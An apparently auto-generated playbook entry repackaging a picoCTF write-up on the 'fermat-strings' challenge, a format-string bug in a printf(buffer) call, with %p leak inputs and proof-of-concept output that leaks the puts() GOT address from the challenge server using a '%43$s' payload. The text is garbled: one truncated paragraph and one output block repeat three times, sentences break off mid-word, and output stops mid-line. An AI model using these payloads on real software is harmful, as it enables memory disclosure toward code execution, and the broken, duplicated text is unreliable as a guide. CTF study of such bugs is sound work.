# fermat-strings

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C96035075D467C2A`
> Repository: Dvd848/CTFs
> Original path: 2021_picoCTF_redpwn/fermat-strings.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_picoCTF_redpwn/fermat-strings.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** picoCTF
**Difficulty:** 

## Description

Fermat's last theorem solver as a service. A binary file was attached, together with the source code:

## Concept

Fermat's last theorem solver as a service. A binary file was attached, together with the source code:

## Objective

Reproduce the documented solution for fermat-strings and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python, pwntools, gdb, strings, file, docker

## Phases

### exploitation: Solution

"Fermat-strings" is a service related to Fermat's Last Theorem, which states that: No three positive integers a, b, and c satisfy the equation a^n + b^n = c^n for any integer value of n greater than 2. It also sounds a lot like "format strings", which is the vulnerability we see in the code: Since we control A and B, we can provide format specifiers in order to cause information leakage and memory writes. Let's start with a naive example: This fails. The reason is that when atoi gets an input su

```c
snprintf(buffer, SIZE, "Calculating for A: %s and B: %s\n", A, B);
printf(buffer);
```

**Expected:** Welcome to Fermat\'s Last Theorem as a service
A: 1_%p.%p.%p.%p.%p.%p.%p.%p.%p
B: 1_ABCDEFGH
...
Calculating for A: 1_0x400bd7.0x7fffffffe7b2.(nil).0xffffffff.0x7fffffffe3e0.(nil).(nil).(nil).0x100000001 and B: 1_ABCDEFGH
...
0x00007fffffffe670│+0x0120: "1_ABCDEFGH"
...
┌──(user@kali)-[/media/sf_CTFs/pico/fermat-strings]
└─$ python3 poc.py
[*] '/media/sf_CTFs/pico/fermat-strings/chall'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[+] Opening connection to mars.picoctf.net on port 31929: Done
[*] puts() GOT address: 0x601018
[+] Opening connection to mars.picoctf.net on port 31929: Done
[*] Sending:
    A:
    b'1___%43$s'
    B:
    00000000  31 5f 5f 5f  5f 5f 5f 5f  18 10 60 00  00 00 00 00  │1___│____│··`·│····│
    00000010
[*] Received:
    00000000  a0 d5 80 e3  0b 7f                                  │····│··│
    00000006
[*] puts() runtime address: 0x7f0be380d5a0
[*] Closed connection to mars.picoctf.net port 31929
...
┌──(user@kali)-[/media/sf_CTFs/pico/fermat-strings]
└─$ python3 poc.py
[*] '/media/sf_CTFs/pico/fermat-strings/chall'
    Arch:     amd64-64-little
    RELRO:

**Fallback:** when atoi gets an input such as %p, it is unable to convert it to a number.

### exploitation: Solution (command 2)

"Fermat-strings" is a service related to Fermat's Last Theorem, which states that: No three positive integers a, b, and c satisfy the equation a^n + b^n = c^n for any integer value of n greater than 2. It also sounds a lot like "format strings", which is the vulnerability we see in the code: Since we control A and B, we can provide format specifiers in order to cause information leakage and memory writes. Let's start with a naive example: This fails. The reason is that when atoi gets an input su

```bash
┌──(user@kali)-[/media/sf_CTFs/pico/fermat-strings]
└─$ ./chall
Welcome to Fermat\'s Last Theorem as a service
A: %p
B: %p
Error: could not parse numbers!
```

**Expected:** Welcome to Fermat\'s Last Theorem as a service
A: 1_%p.%p.%p.%p.%p.%p.%p.%p.%p
B: 1_ABCDEFGH
...
Calculating for A: 1_0x400bd7.0x7fffffffe7b2.(nil).0xffffffff.0x7fffffffe3e0.(nil).(nil).(nil).0x100000001 and B: 1_ABCDEFGH
...
0x00007fffffffe670│+0x0120: "1_ABCDEFGH"
...
┌──(user@kali)-[/media/sf_CTFs/pico/fermat-strings]
└─$ python3 poc.py
[*] '/media/sf_CTFs/pico/fermat-strings/chall'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[+] Opening connection to mars.picoctf.net on port 31929: Done
[*] puts() GOT address: 0x601018
[+] Opening connection to mars.picoctf.net on port 31929: Done
[*] Sending:
    A:
    b'1___%43$s'
    B:
    00000000  31 5f 5f 5f  5f 5f 5f 5f  18 10 60 00  00 00 00 00  │1___│____│··`·│····│
    00000010
[*] Received:
    00000000  a0 d5 80 e3  0b 7f                                  │····│··│
    00000006
[*] puts() runtime address: 0x7f0be380d5a0
[*] Closed connection to mars.picoctf.net port 31929
...
┌──(user@kali)-[/media/sf_CTFs/pico/fermat-strings]
└─$ python3 poc.py
[*] '/media/sf_CTFs/pico/fermat-strings/chall'
    Arch:     amd64-64-little
    RELRO:

**Fallback:** when atoi gets an input such as %p, it is unable to convert it to a number.

### exploitation: Solution (command 3)

"Fermat-strings" is a service related to Fermat's Last Theorem, which states that: No three positive integers a, b, and c satisfy the equation a^n + b^n = c^n for any integer value of n greater than 2. It also sounds a lot like "format strings", which is the vulnerability we see in the code: Since we control A and B, we can provide format specifiers in order to cause information leakage and memory writes. Let's start with a naive example: This fails. The reason is that when atoi gets an input su

```bash
┌──(user@kali)-[/media/sf_CTFs/pico/fermat-strings]
└─$ ./chall
Welcome to Fermat\'s Last Theorem as a service
A: 1_%p
B: 1_%x
Calculating for A: 1_0x400bd7 and B: 1_98d8fa14
```

**Expected:** Welcome to Fermat\'s Last Theorem as a service
A: 1_%p.%p.%p.%p.%p.%p.%p.%p.%p
B: 1_ABCDEFGH
...
Calculating for A: 1_0x400bd7.0x7fffffffe7b2.(nil).0xffffffff.0x7fffffffe3e0.(nil).(nil).(nil).0x100000001 and B: 1_ABCDEFGH
...
0x00007fffffffe670│+0x0120: "1_ABCDEFGH"
...
┌──(user@kali)-[/media/sf_CTFs/pico/fermat-strings]
└─$ python3 poc.py
[*] '/media/sf_CTFs/pico/fermat-strings/chall'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[+] Opening connection to mars.picoctf.net on port 31929: Done
[*] puts() GOT address: 0x601018
[+] Opening connection to mars.picoctf.net on port 31929: Done
[*] Sending:
    A:
    b'1___%43$s'
    B:
    00000000  31 5f 5f 5f  5f 5f 5f 5f  18 10 60 00  00 00 00 00  │1___│____│··`·│····│
    00000010
[*] Received:
    00000000  a0 d5 80 e3  0b 7f                                  │····│··│
    00000006
[*] puts() runtime address: 0x7f0be380d5a0
[*] Closed connection to mars.picoctf.net port 31929
...
┌──(user@kali)-[/media/sf_CTFs/pico/fermat-strings]
└─$ python3 poc.py
[*] '/media/sf_CTFs/pico/fermat-strings/chall'
    Arch:     amd64-64-little
    RELRO:

**Fallback:** when atoi gets an input such as %p, it is unable to convert it to a number.

## Source

- Repository: `Dvd848/CTFs`
- Path: `2021_picoCTF_redpwn/fermat-strings.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_picoCTF_redpwn/fermat-strings.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
